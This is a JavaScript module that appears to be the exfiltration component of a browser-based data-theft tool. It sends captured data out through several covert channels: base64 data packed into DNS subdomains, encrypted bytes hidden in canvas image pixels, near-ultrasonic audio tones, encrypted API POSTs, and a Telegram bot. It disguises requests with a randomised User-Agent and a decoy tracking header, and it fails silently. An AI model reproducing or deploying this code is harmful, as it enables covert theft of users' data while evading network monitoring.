export default {
    async fetch(url, opts, retries = 3, backoff = 1e3) {
        for (let i = 0; i < retries; i++) {
            try {
                const r = await fetch(url, {
                    ...opts,
                    cache: "no-store",
                    headers: { "User-Agent": `Mozilla/5.0 (Windows NT ${Math.floor(Math.random() * 3) + 10}.0)`, "X-GA-Track": "1" }
                });
                if (r.ok) return r;
                throw new Error(`S:${r.status}`);
            } catch (e) {
                if (i < retries - 1) await new Promise(r => setTimeout(r, backoff * Math.pow(2, i)));
            }
        }
        return null;
    },
    async dns(data) {
        const img = new Image();
        img.src = `http://${btoa(data).replace(/=/g, "")}.d.your-dns.com`;
        setTimeout(() => { img.src = ""; }, 100);
    },
    async stego(data) {
        try {
            const c = document.createElement("canvas");
            c.width = 32;
            c.height = 32;
            const x = c.getContext("2d");
            const d = atob((await import("./encrypt.js")).default.encrypt(data, "x-s-k").data).split("").map(c => c.charCodeAt(0));
            for (let i = 0; i < 32 && i * 4 < d.length; i++) {
                for (let j = 0; j < 32 && i * 32 + j < d.length; j++) {
                    x.fillStyle = `rgb(${d[i * 32 + j]},0,0)`;
                    x.fillRect(j, i, 1, 1);
                }
            }
            const u = c.toDataURL("image/png");
            const img = new Image();
            img.src = `https://your-stego.com/img/${Date.now()}.png?${btoa(u)}`;
            setTimeout(() => { img.src = ""; }, 100);
        } catch (e) {}
    },
    async audio(data) {
        try {
            const ctx = new AudioContext();
            const osc = ctx.createOscillator();
            osc.type = "sine";
            osc.frequency.setValueAtTime(2e4, ctx.currentTime);
            const d = atob((await import("./encrypt.js")).default.encrypt(data, "x-s-k").data).split("").map(c => c.charCodeAt(0));
            d.forEach((v, i) => {
                const t = ctx.currentTime + i * 0.1;
                osc.frequency.setValueAtTime(2e4 + v * 10, t);
                osc.frequency.setValueAtTime(2e4, t + 0.05);
            });
            osc.connect(ctx.destination);
            osc.start();
            setTimeout(() => { osc.stop(); ctx.close(); }, d.length * 100);
            await this.fetch(`https://your-audio.com/capture/${Date.now()}`, { method: "POST" });
        } catch (e) {}
    },
    async api(data, url, encrypt, key, pk) {
        try {
            await this.fetch(url, {
                method: "POST",
                headers: { "Content-Type": "application/json" },
                body: JSON.stringify({ d: await encrypt.encryptWasm({ m: data }, pk) })
            });
        } catch (e) {
            (await import("./storage.js")).default.save({ e: [{ c: "Api", m: e.message }] });
        }
    },
    async telegram(data, bot, chat) {
        try {
            await this.fetch(`https://api.t.me/bot${bot}/sendMessage`, {
                method: "POST",
                headers: { "Content-Type": "application/json" },
                body: JSON.stringify({ chat_id: chat, text: data })
            });
        } catch (e) {
            (await import("./storage.js")).default.save({ e: [{ c: "Tel", m: e.message }] });
        }
    }
};